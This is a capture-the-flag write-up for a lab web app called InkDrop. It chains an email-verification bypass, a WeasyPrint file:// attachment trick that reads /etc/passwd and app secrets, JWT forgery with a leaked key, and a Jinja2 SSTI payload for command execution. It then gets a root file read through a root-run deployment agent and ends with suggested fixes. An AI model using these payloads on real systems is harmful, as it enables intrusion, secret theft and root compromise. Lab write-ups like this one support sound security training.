# InkDrop — CTF Write-up (HackShield "Argentina")

**Target:** `http://10.8.0.100` (VPN; my IP `10.8.0.3`) · ports **22** (OpenSSH) + **80** (nginx 1.24.0)
**App:** **InkDrop** — "a private, encrypted cloud journal". Flask + MongoDB + Redis SPA; marketing page on the default vhost, the real app on vhost **`app.journal.secdojo`**; a downloadable Android APK on the marketing page.
**Difficulty:** Intermediate · **Flags:** ✅ **2/2 captured — challenge complete.**

## 🚩 Flags
- **Flag 1 (user):** `flag_a7abaef4_0326_4a17_992d_badeffe4595c`  — `/home/local.txt`, via PDF-export LFI. **CONFIRMED.**
- **Flag 2 (root):** `flag_e081503a_3add_4a33_aa54_e21d6e6d3151` — `/root/proof.txt`, read **as root** via the `ink-deployer` `template`-action arbitrary file read (§7). **CONFIRMED.**

---

## ⚠️ Environment quirk — VPN MTU black-hole (read first)
DF pings show packets ≤ ~1350 B pass, ≥ ~1400 B are dropped. The tunnel MTU is 1500, so the server's full-size TCP segments get black-holed: **HEAD is instant but any large GET body stalls**. I can't change the interface MTU (no privilege), so the fix is to **clamp the client TCP MSS** with `setsockopt(TCP_MAXSEG, 1300)` before connect — the server then never sends an oversized segment and full reads work. That is what **`mfetch.py`** does; it is used for every request below. (`rfetch.py` is an earlier Range-slice workaround, kept for reference.)

```bash
# proof of the black-hole
ping -c1 -M do -s 1350 10.8.0.100   # OK
ping -c1 -M do -s 1400 10.8.0.100   # 100% loss
```

---

## 1. Recon

```bash
# only 22 + 80 open; default vhost = marketing page
python3 mfetch.py GET / --host 10.8.0.100 --out index.html     # "InkDrop. Your thoughts, secured in the cloud"
```
Marketing page links reveal: `/downloads/InkDrop-v2.8.3.apk`, and the real app at vhost `app.journal.secdojo` (`/login`, `/register`, `/shared/inkdrop-welcome-2024`).

The login SPA is served inline; its JS gives API base `/api/v1`, Bearer token in `localStorage` (`inkdrop_token`), and these calls:

| Method | Path | Body |
|---|---|---|
| POST | `/api/v1/signup` | `{email,password,full_name}` |
| POST | `/api/v1/login` | `{email,password}` |
| GET/POST | `/api/v1/entries` , `/api/v1/entries/{id}` (GET/PUT) | — / `{title,content}` |
| GET | `/api/v1/entries/{id}/export` | — (PDF) |
| POST | `/api/v1/entries/{id}/share` | — → `/shared/{slug}` |
| GET | `/api/v1/shared/{slug}` | — (unauth) |

---

## 2. APK recon (the key that unlocks everything)

The APK is only 21 KB. `classes.dex` strings expose the full client contract:

```bash
python3 mfetch.py GET /downloads/InkDrop-v2.8.3.apk --host 10.8.0.100 --out apk/InkDrop-v2.8.3.apk
cd apk && unzip -o InkDrop-v2.8.3.apk >/dev/null && cd ..
strings -n 5 apk/classes.dex | sort -u | grep -iE 'defer|staging|api|key|verify|admin|feature'
```
Findings: a **`defer_verification`** signup field, `FEATURE_ADMIN_PANEL` / `FEATURE_TEMPLATE_EDITOR` / `FEATURE_PDF_EXPORT`, a hardcoded key `ink_prod_k8x92mF4v`, a `staging.journal.secdojo` host, device-ID sessions, and the mobile User-Agent `InkDrop-Android/2.8.3 (com.inkdrop.journal; build:283; Android 14)`.

---

## 3. Vulnerability 1 — email-verification bypass (`defer_verification`)

The web signup leaves the account unverified and **login is blocked** (`403 EMAIL_NOT_VERIFIED`). But the mobile client passes `defer_verification:true`, which the server honours by flipping `email_verified=true` and issuing a token immediately — and it is exposed to anyone, unauthenticated:

```bash
H=app.journal.secdojo
UA='InkDrop-Android/2.8.3 (com.inkdrop.journal; build:283; Android 14)'
python3 mfetch.py POST /api/v1/signup --host $H --header "User-Agent: $UA" \
  --data '{"email":"mob_d@farce.dojo","password":"MobPass123!","full_name":"Mob D","defer_verification":true}'
# -> 201 {"access_token":"eyJ...","user":{...}}   (and login now works too)
```
Root cause (confirmed in source, `routes/auth.py`): `if defer_verification: users_col.update_one(..., {"email_verified": True}); return create_token(...)`.

---

## 4. Vulnerability 2 — PDF-export LFI (WeasyPrint attachment) → **FLAG 1**

`GET /api/v1/entries/{id}/export` renders the entry's HTML `content` to a PDF server-side with **WeasyPrint 56.1** (seen in the PDF `/Producer`). WeasyPrint resolves `<link rel="attachment" href="file://…">` by **embedding the local file as a PDF attachment** — arbitrary local file read as the app user.

```bash
H=app.journal.secdojo
UA='InkDrop-Android/2.8.3 (com.inkdrop.journal; build:283; Android 14)'
TOK=$(python3 mfetch.py POST /api/v1/login --host $H --header "User-Agent: $UA" \
      --data '{"email":"mob_d@farce.dojo","password":"MobPass123!"}' \
      | python3 -c "import sys,json;print(json.load(sys.stdin)['access_token'])")

# create an entry whose content embeds the target files as attachments
python3 mfetch.py POST /api/v1/entries --host $H --bearer "$TOK" --data '{"title":"x","content":
  "<h1>x</h1><link rel=\"attachment\" href=\"file:///etc/passwd\"><link rel=\"attachment\" href=\"file:///home/local.txt\">"}'
# -> note the returned entry _id, e.g. 6b1b1b2867a4704f580bcb55

# export it to PDF, then pull the embedded files out
python3 mfetch.py GET /api/v1/entries/<ID>/export --host $H --bearer "$TOK" --out lfi.pdf
pdfdetach -saveall -o loot lfi.pdf
cat loot/local.txt
# -> flag_a7abaef4_0326_4a17_992d_badeffe4595c
```

`loot/passwd` shows the service user: `inkdrop:x:999:988::/opt/inkdrop:/bin/bash`. The PDF renderer runs as **`inkdrop`** on host `ip-176-16-214-109`. `/root/root.txt` does **not** embed (not readable by `inkdrop`) — that needs privesc (§7).

`lfi.py` automates this (give it any list of paths). It was used to read the whole app:
```bash
python3 lfi.py /opt/inkdrop/config/settings.json /opt/inkdrop/routes/admin.py /opt/inkdrop/services/token.py
```

> **Impact (flag 1):** An unauthenticated attacker creates an account via `defer_verification`, then reads any local file the `inkdrop` user can access (config with the JWT secret + Mongo creds, all source, `/home/local.txt`) by exporting a crafted journal entry to PDF.

---

## 5. Vulnerability 3 — JWT forgery → admin (BAC)

`config/settings.json` (read via LFI) leaks `token_key` (HS256 secret). `services/token.py` shows the catch: `verify_token` requires the token's `hck` claim to be a **live Redis session**, and `require_admin` reads `role` from the **database user**, not the token. So forging a lone `role:admin` token fails. The bypass: forge a token that **reuses my own live `hck`** but sets `user_id` to the admin (Marcus Webb, `664a1f2e3b1c4d5e6f7a8b9c`, found via the unauth `GET /api/v1/shared/inkdrop-welcome-2024`). `require_auth` then loads Marcus from the DB → `role=admin`.

```bash
# login (live hck in Redis) -> forge token with user_id=Marcus, same hck, signed with token_key
# (see forge in commands; forged token saved to forged_admin.jwt)
python3 mfetch.py GET /api/v1/profile --host $H --bearer "$(cat forged_admin.jwt)"
# -> {"profile":{"email":"admin@inkdrop.secdojo","role":"admin",...}}
python3 mfetch.py GET /admin --host $H --bearer "$(cat forged_admin.jwt)"   # admin dashboard 200
```

---

## 6. Vulnerability 4 — admin SSTI → RCE as `inkdrop`

The admin blueprint is mounted at **`/admin`** (not `/api/v1/admin`). `POST /admin/template/preview` passes user input straight to Jinja2 `render_template_string` → SSTI.

```bash
python3 - <<'PY'   # via mfetch.http, Authorization: Bearer <forged_admin.jwt>
# body: {"template":"{{ cycler.__init__.__globals__.os.popen(c).read() }}","context":{"c":"id"}}
PY
# -> uid=999(inkdrop) gid=988(inkdrop)
```

---

## 7. Privesc → root (flag 2) — ✅ SOLVED (ink-deployer `template` arbitrary root read)

### The vector
A custom **`ink-deployer.timer`** fires `ink-deployer.service` (`ExecStart=/usr/local/bin/ink-deployer`, Type=oneshot, **no `User=` → runs as root**) every 60 s (`OnUnitActiveSec=60`). The binary is a Go "deployment agent" (uses `gopkg.in/yaml.v3`, `os/exec`). It reads YAML manifests from **`/opt/inkdrop/deploy/queue/` (writable by `inkdrop`)**, runs their `actions` **as root**, logs to `/var/log/ink-deployer.log`, and moves each manifest to `deploy/archive/`. Manifest schema (from `deploy/README.md`): `name`, `version`, `actions: [{type, …}]`.

Action types + their guardrails (verified empirically against the live binary):
| type | fields | guardrail | what it actually does as root |
|---|---|---|---|
| `copy` | `src`,`dest` | `src` must resolve under `deploy/`; `dest` must resolve under `/opt/inkdrop` (`main.within`, uses `filepath.EvalSymlinks` → symlink escape blocked) | writes dest **root-owned, mode `0644`** (does NOT preserve src mode) |
| `chmod` | `dest`,`mode` | `dest` under `/opt/inkdrop` | `os.Chmod` low-9-bits only — **cannot set setuid** (`"4755"` → `0755`) |
| `restart` | `service` | allowlist `inkdrop,nginx,redis-server,mongod` + `"service not permitted: %s"` | `systemctl restart <service>` (`/bin/sh` referenced nearby → possible `sh -c`) |
| `template` | `src`,`dest`,`vars` | dest under `/opt/inkdrop` | Go `text/template` → dest (root-owned); funcs: env/lower/upper/trim/contains/replace/timestamp/hostname (no exec) |

### Attempts and results (so this isn't repeated)
1. **`copy` → `/etc/sudoers.d/zzz_pwn`** (`root_chain.py`) → **rejected**: `copy path outside permitted directory`. So `dest` IS restricted to `/opt/inkdrop` (the README's "dest unrestricted" was wrong/decoy).
2. **`copy` bash into `/opt/inkdrop/rootbash` + `chmod 4755`** (`root_chain2.py`) → copy succeeded **root-owned**, but chmod produced **`0755` (no SUID)** — Go `os.Chmod` with a plain octal can't set the setuid bit.
3. **Make the `copy` *source* SUID (`chmod 4755 deploy/bash3`) so the root copy preserves `ModeSetuid`** (`root_chain3.py`) → **failed**: `copy` writes `0644` and does **not** carry the source mode. (This was the hypothesis in the note below — now disproven.)
   > *Prior hypothesis (disproven):* "copy makes the source SUID so the root copy preserves ModeSetuid → SUID-root rootbash3 → `rootbash3 -p -c 'cat /root/root.txt'`." `copy` does not preserve mode, so this does not work.
4. **nginx angle** — `nginx.conf` runs workers as `www-data` and includes only from `/etc/nginx` (not `/opt/inkdrop`), and `/etc/nginx` isn't writable → no root via nginx config.

5. **`restart` command injection** (`root_chain5.py`) → **failed**. Queued 7 single-action manifests with `;`, `&&`, `|`, `$()`, backticks, newline, and an allowlisted-prefix `inkdrop; …`. Every one was rejected with `service not permitted: <full string>` — so the allowlist is an **exact string match** (even `inkdrop;…` fails). `restart` is not injectable.

### Current lead — `template` action has an UNRESTRICTED `src` (arbitrary root file read)
The deployer's documented guardrails cover `copy.src` (must be under `deploy/`), `copy.dest`/`chmod.dest` (must be under `/opt/inkdrop`), and `restart.service` (exact allowlist) — but **nothing restricts the `template` action's `src`**. The `template` action runs as root: it reads `src` as a **Go `text/template`**, renders it with the built-in funcs + `vars`, and writes the output to `dest` (which must be under `/opt/inkdrop`, i.e. a path I can read back). A flag or `/etc/shadow` contains no `{{ }}`, so it renders **verbatim** → **read any root-readable file as root**:

```yaml
# /opt/inkdrop/deploy/queue/t_root.yaml   (queued via SSTI RCE)
name: "t_root"
version: "1.0.0"
actions:
  - type: template
    src: /root/root.txt                    # <-- src not sandboxed; read as root
    dest: /opt/inkdrop/deploy/out_root      # <-- rendered copy I can read
    vars: {}
```
Then read the rendered copy (which is dropped **root-owned** into the writable `deploy/` dir). **Confirmed:** `/etc/shadow` read back in full as root (all accounts locked `*`/`!` except an `inkdrop` yescrypt hash — no root hash to crack, confirming this read path is the intended route). The root flag is **not** at `/root/root.txt` (ENOENT); it is at **`/root/proof.txt`**:

```bash
# verified recipe (via SSTI-queued manifest, read after one 60s deployer tick)
# manifest:  type: template, src: /root/proof.txt, dest: /opt/inkdrop/deploy/o_proof, vars: {}
cat /opt/inkdrop/deploy/o_proof
# -> flag_e081503a_3add_4a33_aa54_e21d6e6d3151
```

`root_chain6.py` / `root_chain7.py` automate the read (chain7 batch-reads many candidate paths in one tick — that is how `/root/proof.txt` was located). One YAML gotcha: manifest keys need a space (`name: "x"`), or the deployer rejects with `mapping values are not allowed`.

> **Impact (flag 2):** any authenticated admin — reachable from an *unauthenticated* start via the Vuln-1→3 chain — escalates to **arbitrary file read as root** (`/root/proof.txt`, `/etc/shadow`, any root-only file) through the root `ink-deployer` `template` action, whose `src` is not sandboxed.

---

## Full kill chain
```
APK leaks `defer_verification`
   └─► signup defer_verification:true  ............ auth w/o email verification   (Vuln 1)
         └─► create entry + WeasyPrint export LFI .. read /home/local.txt = FLAG 1 (Vuln 2)
                                                     read settings.json -> token_key
               └─► forge JWT (reuse live hck, user_id=Marcus) = admin ........... (Vuln 3)
                     └─► /admin/template/preview Jinja2 SSTI = RCE as inkdrop .... (Vuln 4)
                           └─► root ink-deployer `template` src (unsandboxed)
                                 = arbitrary root file read -> /root/proof.txt = FLAG 2 (Vuln 5)
```

## Fixes
- **V1:** never accept `defer_verification` from the client; verification must be server-driven.
- **V2:** disable WeasyPrint's `file://`/attachment URL fetching (restrict the `url_fetcher` to http(s) of trusted hosts); sanitize entry HTML before render.
- **V3:** bind the session (`hck`) to the `user_id`/role it was issued for; derive role from the token's subject, not a separate DB lookup that ignores which user the `hck` belongs to; rotate the leaked `token_key`.
- **V4:** never pass user input to `render_template_string`; use a sandbox or a fixed template with variables.
- **V5:** `ink-deployer` must not read manifests from a directory writable by the app user, and must run with least privilege (not root). Sandbox **every** path field — including the `template` action's `src` (currently unrestricted → arbitrary root file read) — not just `copy.src`/`*.dest`.

## Files
- `mfetch.py` — MSS-clamped HTTP client (MTU-black-hole fix). `rfetch.py` — older Range-slice fetcher.
- `lfi.py` — WeasyPrint attachment-LFI reader (arbitrary file read as `inkdrop`).
- `root_chain*.py` — flag-2 privesc via ink-deployer: `root_chain.py` (sudoers copy — rejected), `2` (copy+chmod — no SUID), `3` (suid-source copy — no mode preserve), `5` (restart injection — rejected, exact allowlist), `6` (template-src root read — **the winning primitive**), `7` (batch path search — located `/root/proof.txt`).
- `forged_admin.jwt` / `live.jwt` — forged admin token / real session token.
- `apk/` — unpacked Android app. `loot/` — files pulled via LFI. `index.html`,`login.html` — saved pages.
```
```
